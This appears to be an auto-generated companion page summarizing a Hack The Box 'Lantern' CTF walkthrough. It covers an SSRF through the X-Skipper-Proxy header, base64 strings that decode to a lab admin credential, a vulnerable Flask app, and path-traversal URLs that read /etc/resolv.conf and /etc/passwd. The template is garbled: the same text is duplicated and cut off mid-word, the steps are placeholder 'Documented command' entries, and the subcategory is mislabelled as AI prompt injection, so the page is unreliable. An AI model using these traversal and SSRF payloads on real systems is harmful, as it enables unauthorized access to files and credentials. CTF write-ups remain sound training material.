# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2DD6B012F69C7003`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Lantern/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Lantern/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, enumerate ports and services 22/tcp ssh 80/tcp http Skipper Proxy 3000/tcp ppp By enumerating the web-contents, we only get a useful page /vacancies But there is only a api to submit resume Let's check the other sub-domains or virtual machine, it would be the service of port 3000, but sadly we could not find anything. When we review http://lantern.htb:3000, it would redirect to /login.php And when we check the source code, we can find a import service Blazor So come back to the nmap file And when we find the exploit from exploit-db, we find the SSRF vulner. X-Skipper-Proxy v0.13.237 - Server Side Request Forgery (SSRF) Then let's identifying vulnerabilities. The testing procedure is simple—add an specific header (X-Skipper-Proxy) to the http request. We can do it in BurpSuite: When we try a random port for example 9999, it returns “503 Service Unavailable" So, we have basically verifi

## Concept

1, enumerate ports and services 22/tcp ssh 80/tcp http Skipper Proxy 3000/tcp ppp By enumerating the web-contents, we only get a useful page /vacancies But there is only a api to submit resume Let's check the other sub-domains or virtual machine, it would be the service of port 3000, but sadly we could not find anything. When we review http://lantern.htb:3000, it would redirect to /login.php And when we check the source code, we can find a import service Blazor So come back to the nmap file And when we find the exploit from exploit-db, we find the SSRF vulner. X-Skipper-Proxy v0.13.237 - Server Side Request Forgery (SSRF) Then let's identifying vulnerabilities. The testing procedure is simple—add an specific header (X-Skipper-Proxy) to the http request. We can do it in BurpSuite: When we try a random port for example 9999, it returns “503 Service Unavailable" So, we have basically verifi

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, burpsuite, python, file, john, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** The Skipper Proxy is a reverse proxy server and HTTP router built in Go. It’s designed to manage traffic in modern web architectures, handling HTTP requests and routing them to the appropriate backend services based on various rules and configurations

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
"InternaLantern.dll": "sha256-pblWkC\/PhCCSxn1VOi3fajA0xS3mX\/\/RC0XvAE\/n5cI=

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
employee1.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("SGVhZCBvZiBzYWxlcyBkZXBhcnRtZW50LCBlbWVyZ2VuY3kgY29udGFjdDogKzQ0MTIzNDU2NzgsIGVtYWlsOiBqb2huLnNAZXhhbXBsZS5jb20="));
employee2.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("SFIsIGVtZXJnZW5jeSBjb250YWN0OiArNDQxMjM0NTY3OCwgZW1haWw6IGFubnkudEBleGFtcGxlLmNvbQ=="));
employee3.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("RnVsbFN0YWNrIGRldmVsb3BlciwgZW1lcmdlbmN5IGNvbnRhY3Q6ICs0NDEyMzQ1Njc4LCBlbWFpbDogY2F0aGVyaW5lLnJAZXhhbXBsZS5jb20="));
employee4.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("UFIsIGVtZXJnZW5jeSBjb250YWN0OiArNDQxMjM0NTY3OCwgZW1haWw6IGxhcmEuc0BleGFtcGxlLmNvbQ=="));
employee5.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("SnVuaW9yIC5ORVQgZGV2ZWxvcGVyLCBlbWVyZ2VuY3kgY29udGFjdDogKzQ0MTIzNDU2NzgsIGVtYWlsOiBsaWxhLnNAZXhhbXBsZS5jb20="));
employee6.InternalInfo = Encoding.UTF8.GetString(Convert.FromBase64String("U3lzdGVtIGFkbWluaXN0cmF0b3IsIEZpcnN0IGRheTogMjEvMS8yMDI0LCBJbml0aWFsIGNyZWRlbnRpYWxzIGFkbWluOkFKYkZBX1FAOTI1cDlhcCMyMi4gQXNrIHRvIGNoYW5nZSBhZnRlciBmaXJzdCBsb2dpbiE="));

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
Head of sales department, emergency contact: +4412345678, email: john.s@example.com
HR, emergency contact: +4412345678, email: anny.t@example.com
FullStack developer, emergency contact: +4412345678, email: catherine.r@example.com
PR, emergency contact: +4412345678, email: lara.s@example.com
Junior .NET developer, emergency contact: +4412345678, email: lila.s@example.com
System administrator, First day: 21/1/2024, Initial credentials admin:AJbFA_Q@925p9ap#22. Ask to change after first login!

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```text
from flask import Flask, render_template, send_file, request, redirect, json
from werkzeug.utils import secure_filename
import os

app=Flask("__name__")

@app.route('/')
def index():
    if request.headers['Host'] != "lantern.htb":
        return redirect("http://lantern.htb/", code=302)
    return render_template("index.html")

@app.route('/vacancies')
def vacancies():
    return render_template('vacancies.html')

@app.route('/submit', methods=['POST'])
def save_vacancy():
    name = request.form.get('name')
    email = request.form.get('email')
    vacancy = request.form.get('vacancy', default='Middle Frontend Developer')

    if 'resume' in request.files:
        try:
            file = request.files['resume']
            resume_name = file.filename
            if resume_name.endswith('.pdf') or resume_name == '':
                filename = secure_filename(f"resume-{name}-{vacancy}-latern.pdf")
                upload_folder = os.path.join(os.getcwd(), 'uploads')
                destination = '/'.join([upload_folder, filename])
                file.save(destination)
            else:
                return "Only PDF files allowed!"
        except:
            return "Something went wrong!"
    return "Thank you! We will conact you very soon!"

@app.route('/PrivacyAndPolicy')
def sendPolicyAgreement():
    lang = request.args.get('lang')
    file_ext = request.args.get('ext')
    try:
            return send_file(f'/var/www/sites/localisation/{lang}.{file_ext}') 
    except: 
            return send_file(f'/var/www/sites/localisation/default/policy.pdf', 'application/pdf')

if __name__ == '__main__':
    app.run(host='127.0.0.1', port=8000)
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
/etc/resolv.conf
http://lantern.htb/PrivacyAndPolicy?lang=../../../../etc/resolv&ext=conf

# This is /run/systemd/resolve/stub-resolv.conf managed by man:systemd-resolved(8).
# Do not edit.
#
# This file might be symlinked as /etc/resolv.conf. If you're looking at
# /etc/resolv.conf and seeing this text, you have followed the symlink.
#
# This is a dynamic resolv.conf file for connecting local clients to the
# internal DNS stub resolver of systemd-resolved. This file lists all
# configured search domains.
#
# Run "resolvectl status" to see details about the uplink DNS servers
# currently in use.
#
# Third party programs should typically not access this file directly, but only
# through the symlink at /etc/resolv.conf. To manage man:resolv.conf(5) in a
# different way, replace this symlink by a static file or a different symlink.
#
# See man:systemd-resolved.service(8) for details about the supported modes of
# operation for /etc/resolv.conf.

nameserver {target_ip}
options edns0 trust-ad
search .

/etc/passwd
http://lantern.htb/PrivacyAndPolicy?lang=../../../../&ext=./etc/passwd

tomas:x:1000:1000:tomas:/home/tomas:/bin/bash
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Lantern/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Lantern/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
